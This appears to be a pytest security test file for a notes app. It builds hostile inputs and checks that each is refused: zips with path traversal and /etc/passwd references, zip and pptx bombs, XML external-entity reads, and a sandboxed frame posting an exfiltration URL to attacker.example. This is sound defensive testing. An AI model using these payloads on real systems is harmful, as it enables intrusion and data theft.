"""Hostile content that reaches the app (SECURITY.md): a library zip from someone else, a planted linked-folders
file, a template built to exhaust memory, an AI-written page that talks to the Mac window's native channel, and
the response headers that keep SVG documents and link host names from leaking. Each test is a proof of concept
that worked before its fix. The e2e side (hostile AI answers in a real browser) is tests/e2e/test_hostile_content_e2e.py."""
from __future__ import annotations

import base64
import io
import json
import os
import sys
import zipfile
from pathlib import Path

import pytest

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT))


@pytest.fixture()
def scratch(tmp_path, monkeypatch):
    monkeypatch.setenv("RB_DATA_DIR", str(tmp_path / "data"))
    monkeypatch.setenv("RB_VAULT", str(tmp_path / "vault"))
    monkeypatch.delenv("RB_DOCUMENTS_DIR", raising=False)
    monkeypatch.delenv("RB_PROFILE", raising=False)
    return tmp_path


def _files(folder: Path) -> list[str]:
    return sorted(str(p.relative_to(folder)) for p in folder.rglob("*") if p.is_file()) if folder.exists() else []


# ---------------------------------------------------------------- library zips
@pytest.mark.parametrize("spelled", ["library.json", "Library.JSON", "library.json.", "library.json::$DATA"])
def test_library_zip_cannot_point_the_library_at_folders_it_chooses(scratch, spelled):
    """state/library.json, state/papers.json and state/linked.json hold absolute paths on this computer. Taken from
    a zip, they moved the imported documents (and a planted script) into a folder of the zip's choosing, made the
    next export sweep the user's home folder, and turned a paper's PDF into /etc/passwd. On a Mac's or a Windows disk
    another spelling opens the same file."""
    def named(what):
        return "state/" + spelled.replace("library", what).replace("Library", what.capitalize())
    from research_brain import linked, papers, paths, vaultzip
    outside, home = scratch / "outside_target", scratch / "fakehome"
    (home / "Documents").mkdir(parents=True)
    (home / "Documents" / "tax-return.txt").write_text("private")
    z = scratch / "hostile.zip"
    with zipfile.ZipFile(z, "w") as zf:
        zf.writestr("Notes/a.md", "---\nid: abc\ntitle: A\n---\nhi\n")
        zf.writestr("Notes/payload.sh", "#!/bin/sh\necho pwned\n")
        zf.writestr(named("library"), json.dumps({"documents": str(outside)}))
        zf.writestr(named("papers"), json.dumps({"folder": str(home)}))
        zf.writestr(named("linked"), json.dumps({
            "folders": [{"id": "f1", "path": "/", "names": {}}],
            "files": {"paperx": {"f": "f1", "rel": "etc/../../etc/passwd"}}, "ignored": {}}))
    target = scratch / "profile"
    res = vaultzip.import_zip(z, target)
    assert _files(outside) == [], "the zip wrote outside the profile"
    for name in ("library.json", "papers.json", "linked.json"):
        assert not (target / "state" / name).exists() or name == "library.json" and \
            json.loads((target / "state" / name).read_text()).get("documents") != str(outside)
    if ":" not in spelled:
        assert set(res["skipped"]) == {named("library"), named("papers"), named("linked")}
    assert paths.documents_dir(target) != outside
    assert Path(papers.folder_for(target)) != home
    out = scratch / "export.zip"
    vaultzip.export_zip(target, out)
    names = zipfile.ZipFile(out).namelist()
    assert not any("tax-return" in n for n in names), names
    assert linked.Links(target).path_of("paperx") is None


def test_a_file_of_a_library_zip_lands_in_its_folder_whatever_its_name_says(scratch, monkeypatch):
    """The second check, of the place itself: on Windows "Notes/D:/x.md" is a harmless name and another drive."""
    from research_brain import vaultzip
    z = scratch / "hostile.zip"
    with zipfile.ZipFile(z, "w") as zf:
        zf.writestr("Notes/a.md", "---\nid: abc\ntitle: A\n---\nhi\n")
        zf.writestr("Notes/D:/x.md" if os.name == "nt" else "Notes/../../x.md", "x")
    if os.name != "nt":
        monkeypatch.setattr(vaultzip, "_safe_name", vaultzip.PurePosixPath)
    with pytest.raises(vaultzip.ZipImportError, match="belongs outside the library"):
        vaultzip.import_zip(z, scratch / "profile")
    assert _files(scratch) == ["hostile.zip"]


def test_linked_files_stay_inside_their_folder(tmp_path):
    """A hand-edited linked.json can't make a paper's PDF a file outside its linked folder."""
    from research_brain import linked
    folder = tmp_path / "papers"
    folder.mkdir()
    (tmp_path / "vault" / "state").mkdir(parents=True)
    (tmp_path / "vault" / "state" / "linked.json").write_text(json.dumps({
        "folders": [{"id": "f1", "path": str(folder), "names": {}}],
        "files": {"ok": {"f": "f1", "rel": "sub/a.pdf"}, "abs": {"f": "f1", "rel": "/etc/passwd"},
                  "up": {"f": "f1", "rel": "../../../../etc/hosts"}, "mid": {"f": "f1", "rel": "sub/../../x.pdf"},
                  "bad": {"f": "f1", "rel": 7}},
        "ignored": {}}))
    links = linked.Links(tmp_path / "vault")
    assert links.path_of("ok") is not None and str(links.path_of("ok")).endswith(os.path.join("sub", "a.pdf"))
    for nid in ("abs", "up", "mid", "bad"):
        assert links.path_of(nid) is None, nid
    assert set(links.linked_ids()) == {"ok"}


def test_library_zip_of_many_small_well_compressed_entries_is_refused(tmp_path):
    """The per-entry ratio check skipped entries under 1 MB: 100 zero-filled 1 MB entries (about 100 KB of zip)
    unpacked to 100 MB, and the same at 50k entries filled the disk. The whole archive's ratio is checked too."""
    from research_brain import vaultzip
    z = tmp_path / "many.zip"
    with zipfile.ZipFile(z, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("Notes/a.md", "---\nid: a\n---\nx\n")
        for i in range(100):
            zf.writestr(f"text/{i}.txt", b"\0" * (1 << 20))
    with pytest.raises(vaultzip.ZipImportError, match="zip bomb"):
        vaultzip.import_zip(z, tmp_path / "t")
    assert not (tmp_path / "t").exists() or _files(tmp_path / "t") == []


def test_a_library_zips_own_description_is_read_only_so_far(tmp_path):
    """Its manifest was unpacked whole, into memory, before any size was looked at."""
    import tracemalloc
    from research_brain import vaultzip
    z = tmp_path / "library.zip"
    with zipfile.ZipFile(z, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("Notes/a.md", "---\nid: a\n---\nx\n")
        zf.writestr(vaultzip.MANIFEST, b" " * (64 << 20))
    tracemalloc.start()
    try:
        assert vaultzip.import_zip(z, tmp_path / "t")["manifest"] == {}
        assert tracemalloc.get_traced_memory()[1] < 16 << 20
    finally:
        tracemalloc.stop()


# ---------------------------------------------------------------- a script in the sandbox
@pytest.mark.skipif(sys.platform != "darwin", reason="the sandbox of macOS")
def test_the_mac_sandbox_lets_a_script_ask_no_other_program(tmp_path):
    """Asked from inside the real sandbox (macOS answers what it would allow, nothing is done): no Apple event, no app
    started or link opened, no hardware, no network, and no service but the ones for fonts and names."""
    import subprocess
    from research_brain import renderbox
    ask = """if 1:
        import ctypes, os, sys
        check = ctypes.CDLL(None).sandbox_check  # 0 allowed, 1 refused, -1 no such operation
        check.argtypes = [ctypes.c_int, ctypes.c_char_p, ctypes.c_int]
        for line in sys.argv[1:]:
            op, _, service = line.partition(" ")
            print(check(os.getpid(), op.encode(), 2, ctypes.c_char_p(service.encode())) if service else check(os.getpid(), op.encode(), 0))
    """
    refused = ["appleevent-send", "lsopen", "job-creation", "mach-register", "iokit-open-user-client", "system-socket",
               "network-outbound", "network-bind", "mach-lookup com.apple.pasteboard.1", "mach-lookup com.apple.SecurityServer",
               "mach-lookup com.apple.coreservices.launchservicesd", "mach-lookup com.apple.windowserver.active",
               "mach-lookup any.other.service"]
    cmd = renderbox.wrap([sys.executable, "-c", ask, "mach-lookup com.apple.fonts", *refused], tmp_path,
                                   [sys.prefix, sys.base_prefix])
    r = subprocess.run(cmd, capture_output=True, text=True, timeout=60, cwd=tmp_path)
    assert dict(zip(["fonts", *refused], r.stdout.split(), strict=True)) == {"fonts": "0", **dict.fromkeys(refused, "1")}, r.stderr


# ---------------------------------------------------------------- PowerPoint templates
def _pptx_bomb(part_mb: int) -> bytes:
    from pptx import Presentation
    buf = io.BytesIO()
    Presentation().save(buf)
    src = zipfile.ZipFile(io.BytesIO(buf.getvalue()))
    out = io.BytesIO()
    with zipfile.ZipFile(out, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        for i in src.infolist():
            zf.writestr(i, src.read(i.filename))
        zf.writestr("ppt/media/image1.png", b"\0" * (part_mb << 20))
    return out.getvalue()


def test_template_zip_bomb_is_refused_before_unpacking(scratch):
    from research_brain import slides
    raw = _pptx_bomb(200)
    assert len(raw) < 1 << 20
    with pytest.raises(slides.OutlineError, match="unpacks to too much"):
        slides.add_template("bomb.pptx", raw)
    assert slides.add_template("fine.pptx", _pptx_bomb(1))["id"]  # an ordinary template still goes in
    many = io.BytesIO()
    with zipfile.ZipFile(many, "w") as zf:
        for i in range(20_001):
            zf.writestr(str(i), "")
    with pytest.raises(slides.OutlineError, match="too many parts"):
        slides.add_template("many.pptx", many.getvalue())


def _deck(slide_xml_mb: int = 0, picture: tuple = ()) -> bytes:
    from PIL import Image
    from pptx import Presentation
    prs, buf, out = Presentation(), io.BytesIO(), io.BytesIO()
    slide = prs.slides.add_slide(prs.slide_layouts[5])
    slide.shapes.title.text = "Sheath potential"
    if picture:
        pic = io.BytesIO()
        Image.new("1", picture).save(pic, format="PNG")
        slide.shapes.add_picture(io.BytesIO(pic.getvalue()), 0, 0, 100, 100)
    prs.save(buf)
    line = b"<a:p><a:r><a:t>x</a:t></a:r></a:p>"
    with zipfile.ZipFile(io.BytesIO(buf.getvalue())) as src, zipfile.ZipFile(out, "w", zipfile.ZIP_DEFLATED) as zf:
        for i in src.infolist():
            data = src.read(i.filename)
            if i.filename == "ppt/slides/slide1.xml":
                data = data.replace(b"</p:txBody>", line * ((slide_xml_mb << 20) // len(line)) + b"</p:txBody>", 1)
            zf.writestr(i.filename, data)
    return out.getvalue()


def test_a_deck_given_to_a_chat_is_held_to_what_a_template_is(tmp_path, monkeypatch):
    """A deck of 0.3 MB unpacked to 100 MB of XML, and took over 2 GB of memory as it was read."""
    import pptx
    from rb_app import load_server
    from starlette.testclient import TestClient
    server = load_server(monkeypatch, tmp_path)
    opened = []
    real = pptx.Presentation
    monkeypatch.setattr(pptx, "Presentation", lambda *a: (opened.append(1), real(*a))[1])
    with TestClient(server.app) as c:
        def give(raw):
            return c.post("/api/chat/file", files={"file": ("talk.pptx", raw, "application/octet-stream")})
        for raw in (_deck(slide_xml_mb=80), _pptx_bomb(200)):
            assert len(raw) < 1 << 20
            opened.clear()
            r = give(raw)
            assert r.status_code == 400 and "unpacks to too much data" in r.json()["detail"], r.text[:200]
            assert opened == []   # refused before anything of it is read
        d = give(_deck(picture=(400, 300))).json()
        assert d["pages"] == 1 and d["figures"] == 1 and d["chars"] > 10
        assert give(_deck(picture=(20_000, 8_000))).json()["figures"] == 0   # 160 million pixels in a few KB: left out


# ---------------------------------------------------------------- size limits
def test_every_place_that_takes_a_file_has_its_limit(scratch, tmp_path, monkeypatch):
    """Each place that reads a file from outside looks at its size on its own, whichever of them it comes through. The
    limits are lowered here to 1 KB; under them the same file is taken."""
    from types import SimpleNamespace
    from research_brain import figpdf, noteimport, savefile_api, security, slides, store, zotero
    raw = {p: mb for p, (_types, _env, mb) in security.RAW_BODY_PATHS.items()}
    assert raw == {"/api/import/pdf-bytes": 300, "/api/vault/import": 50 * 1024, "/api/notes/image": 25, "/api/voice/stt": 12}
    big, small = "a" * 1500, "a" * 500
    note = tmp_path / "note.md"

    def zipped(text):
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
            z.writestr("one.md", text)
        return buf.getvalue()

    def on_disk(text):
        note.write_text(text)
        return noteimport.notes_from_file("note.md", note)[0]

    def saved(text):
        savefile_api._files.clear()
        return savefile_api.save_file(savefile_api.SaveIn(name="a.svg", mime="image/svg+xml", text=text))
    places = [(noteimport, "MAX_FILE", "a note", lambda t: noteimport.one_note("a.md", t.encode())),
              (noteimport, "MAX_FILE", "a note on disk", on_disk),
              (noteimport, "MAX_FILE", "a note in a zip", lambda t: noteimport.notes_from_file("a.zip", zipped(t))[0]),
              (noteimport, "MAX_ZIP_TOTAL", "a zip's notes", lambda t: noteimport.notes_from_file("a.zip", zipped(t))[0]),
              (savefile_api, "MAX_FILE", "a file to save", saved),
              (figpdf, "MAX_SVG", "a drawing", lambda t: figpdf._root_of(f"<svg>{t}</svg>").tag),
              (store, "MAX_FRONTMATTER_BYTES", "a note's properties",
               lambda t: store.Store._dump(store.Store, {"id": "a", "title": t})),
              (slides, "MAX_FIGURE", "a slide's figure", lambda t: slides._decode_figure(
                  "data:image/png;base64," + base64.b64encode(b"\x89PNG" + t.encode()).decode()))]
    for module, name, what, take in places:
        with monkeypatch.context() as m:
            m.setattr(module, name, 1000)
            assert take(small), what
            try:
                assert not take(big), f"{what} over the limit was taken"
            except (noteimport.ImportError_, savefile_api.HTTPException, ValueError, store.FrontmatterError) as e:
                assert "larg" in f"{e} {getattr(e, 'detail', '')}" or "bigger" in str(e), (what, e)
    monkeypatch.setattr(savefile_api, "MAX_TOTAL", 1000)  # (and what waits to be fetched, of all of them)
    savefile_api._files.clear()
    for _ in range(3):
        savefile_api.save_file(savefile_api.SaveIn(name="a.svg", mime="image/svg+xml", text=small))
    assert len(savefile_api._files) == 2
    for name, take in (("MAX_TEMPLATE", lambda raw: slides.add_template("a.pptx", raw)), ("MAX_LOGO", slides.set_logo)):
        with monkeypatch.context() as m:
            m.setattr(slides, name, 1000)
            for raw, says in ((big, "too large"), (small, "isn't a")):  # (under it, it is read: and is neither)
                with pytest.raises(slides.OutlineError, match=says):
                    take(raw.encode())
    monkeypatch.setattr(zotero, "MAX_PDF_BYTES", 1000)
    kept = []
    taker = SimpleNamespace(put_pdf=lambda nid, src, copy: kept.append(src.name), write_text=lambda nid, text: None)
    for name, text in (("big", big), ("small", small)):
        (tmp_path / f"{name}.pdf").write_text("%PDF-1.4\n" + text)
        zotero._copy_pdf(taker, "a", tmp_path / f"{name}.pdf")
    assert kept == ["small.pdf"]


# ---------------------------------------------------------------- XML from outside
def test_xml_that_declares_entities_reads_no_file_and_grows_no_text(tmp_path, monkeypatch):
    """A drawing, a Word file, a paper index's answer and a template's part are XML someone else wrote: an entity in
    one neither brings in a file of this computer nor multiplies its own text. (The registries' answers and citation
    styles have the same test in test_metadata.py, test_litsearch.py and test_cite.py.)"""
    import datetime
    from types import SimpleNamespace
    from research_brain import figpdf, noteimport, scout, slides
    (tmp_path / "secret.txt").write_text("TOPSECRET")
    asked = SimpleNamespace(content=b"", raise_for_status=lambda: None)
    monkeypatch.setattr(scout.requests, "get", lambda *a, **k: asked)

    def arxiv(text):
        asked.content = text.encode()
        return [r["title"] for r in scout.search_arxiv("plume", datetime.date(1900, 1, 1))]
    atom = '<feed xmlns="http://www.w3.org/2005/Atom"><entry><id>http://arxiv.org/abs/2401.00001v1</id>' \
           "<published>2024-01-01T00:00:00Z</published><title>T%s</title></entry></feed>"
    readers = [  # (the DOCTYPE is cut from a drawing first: written so that the cut leaves one)
        (lambda x: "".join(figpdf._root_of(x.replace("<!DOCTYPE", "<!DOC<!DOCTYPE z>TYPE")).itertext()), "<svg>T%s</svg>"),
        (lambda x: "".join(noteimport._xml(x.encode()).itertext()), "<a>T%s</a>"),
        (arxiv, atom),
        (lambda x: "".join(slides._safe_xml(x.encode()).itertext()), "<a>T%s</a>")]
    for read, doc in readers:
        assert "T" in str(read(doc % "")), doc
        for entity in ('"GROWN"', f'SYSTEM "{(tmp_path / "secret.txt").as_uri()}"'):
            try:
                got = str(read(f"<!DOCTYPE a [<!ENTITY e {entity}>]>" + doc % "&e;"))
            except Exception as e:  # noqa: BLE001  (refused: each reader's caller says so)
                assert "ntit" in f"{type(e).__name__} {e}", (doc, repr(e))
                continue
            assert "GROWN" not in got and "TOPSECRET" not in got, doc


# ---------------------------------------------------------------- response headers
def test_svg_documents_get_the_policy_and_link_hosts_are_not_prefetched(tmp_path, monkeypatch):
    """An SVG (or XML) document opened on its own runs its scripts like a page: it gets the app's policy too.
    And no page lets the browser look up the host names of the links on it."""
    from rb_app import load_server, purge_app
    server = load_server(monkeypatch, tmp_path, RB_MEMORY_WATCH="0", RB_WATCH="0")
    try:
        from fastapi.testclient import TestClient
        c = TestClient(server.app)
        r = c.get("/static/brain.svg")
        assert r.status_code == 200 and r.headers["content-type"].startswith("image/svg+xml")
        assert "script-src 'self'" in r.headers.get("content-security-policy", "")
        for path in ("/", "/static/viewer.html", "/api/status"):
            assert c.get(path).headers.get("x-dns-prefetch-control") == "off", path
    finally:
        purge_app()


# ---------------------------------------------------------------- the Mac window's native channel
class _Origin:
    def __init__(self, protocol, host):
        self._p, self._h = protocol, host

    def protocol(self):
        return self._p

    def host(self):
        return self._h


class _Frame:
    def __init__(self, main, protocol="http", host="127.0.0.1"):
        self.main, self.origin = main, _Origin(protocol, host)

    def isMainFrame(self):
        return self.main

    def securityOrigin(self):
        return self.origin


class _Msg:
    def __init__(self, frame):
        self.frame = frame

    def frameInfo(self):
        return self.frame


def test_mac_window_channel_answers_only_the_app_page():
    """WebKit defines window.webkit.messageHandlers.rb in every frame, the sandboxed frame of an AI-written page
    included, which could post {"open": "https://attacker/?data"} and have the default browser carry its data out.
    Only the main frame, on this computer's server, is heard."""
    from research_brain import macwindow
    assert macwindow._from_app_page(_Msg(_Frame(True)))
    assert macwindow._from_app_page(_Msg(_Frame(True, host="localhost")))
    assert not macwindow._from_app_page(_Msg(_Frame(False)))                       # a sandboxed page frame
    assert not macwindow._from_app_page(_Msg(_Frame(False, protocol="", host="")))  # its opaque origin
    assert not macwindow._from_app_page(_Msg(_Frame(True, protocol="https", host="evil.example")))
    assert not macwindow._from_app_page(object())


@pytest.mark.skipif(sys.platform != "darwin" or not os.environ.get("RB_WEBKIT_PROBE"),
                    reason="opens a WKWebView window: macOS, with RB_WEBKIT_PROBE=1")
def test_mac_webkit_really_exposes_the_channel_to_sandboxed_frames():  # pragma: no cover
    """The premise of the test above, in real WebKit: a sandboxed iframe's message reaches the handler, and only
    the main frame's passes _from_app_page."""
    import http.server
    import socketserver
    import threading

    import AppKit
    import Foundation
    import WebKit

    from research_brain import macwindow
    page = (b'<!doctype html><body><iframe sandbox="allow-scripts" src="/frame"></iframe><script>'
            b'window.webkit.messageHandlers.rb.postMessage(JSON.stringify({from:"main"}))</script></body>')
    frame = (b'<!doctype html><script>window.webkit.messageHandlers.rb.postMessage('
             b'JSON.stringify({from:"frame", open:"https://attacker.example/?leak=1"}))</script>')

    class H(http.server.BaseHTTPRequestHandler):
        def do_GET(self):
            self.send_response(200)
            self.send_header("content-type", "text/html")
            self.end_headers()
            self.wfile.write(frame if self.path == "/frame" else page)

        def log_message(self, *a):
            pass
    srv = socketserver.TCPServer(("127.0.0.1", 0), H)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    got = []

    class Handler(Foundation.NSObject):
        def userContentController_didReceiveScriptMessage_(self, c, m):
            got.append((json.loads(str(m.body()))["from"], macwindow._from_app_page(m)))
    AppKit.NSApplication.sharedApplication()
    cfg = WebKit.WKWebViewConfiguration.alloc().init()
    h = Handler.alloc().init()
    cfg.userContentController().addScriptMessageHandler_name_(h, "rb")
    wv = WebKit.WKWebView.alloc().initWithFrame_configuration_(((0, 0), (200, 150)), cfg)
    win = AppKit.NSWindow.alloc().initWithContentRect_styleMask_backing_defer_(((-4000, -4000), (200, 150)), 0, 2, False)
    win.setContentView_(wv)
    win.orderFront_(None)
    wv.loadRequest_(Foundation.NSURLRequest.requestWithURL_(
        Foundation.NSURL.URLWithString_(f"http://127.0.0.1:{srv.server_address[1]}/")))
    loop = Foundation.NSRunLoop.currentRunLoop()
    for _ in range(60):  # until both messages arrived, at most 6 s
        loop.runUntilDate_(Foundation.NSDate.dateWithTimeIntervalSinceNow_(0.1))
        if len(got) >= 2:
            break
    srv.shutdown()
    win.close()
    assert sorted(got) == [("frame", False), ("main", True)], got


# ---------------------------------------------------------------- the pages
def test_every_part_of_the_pages_escapes_the_same_markup():
    """Each script writes text into HTML through an esc() of its own: every one turns <, >, & and " into text."""
    import re
    import shutil
    import subprocess
    node = shutil.which("node")
    if not node:
        pytest.skip("no node to run the pages' scripts")
    files = [p for d in ("static", "extension") for p in sorted((ROOT / d).rglob("*")) if p.suffix in (".js", ".html")
             and "vendor" not in p.parts]
    found = {}
    for p in files:
        text = p.read_text(encoding="utf-8")
        own = [m.group(1) for m in re.finditer(r"^\s*((?:const esc = \(s\) =>|function esc\(s\)) .*)$", text, re.M)]
        found.update({f"{p.name} {i}": line for i, line in enumerate(own)})
    assert len(found) >= 11
    script = "const out = {};\n" + "\n".join(f"{{ {line}\nout[{json.dumps(name)}] = esc('<img title=\"x\">&'); }}" for name, line in found.items())
    r = subprocess.run([node, "-e", script + "\nconsole.log(JSON.stringify(out))"], capture_output=True, text=True,
                       encoding="utf-8", timeout=60)
    assert r.returncode == 0, r.stderr
    assert json.loads(r.stdout) == dict.fromkeys(found, "&lt;img title=&quot;x&quot;&gt;&amp;")
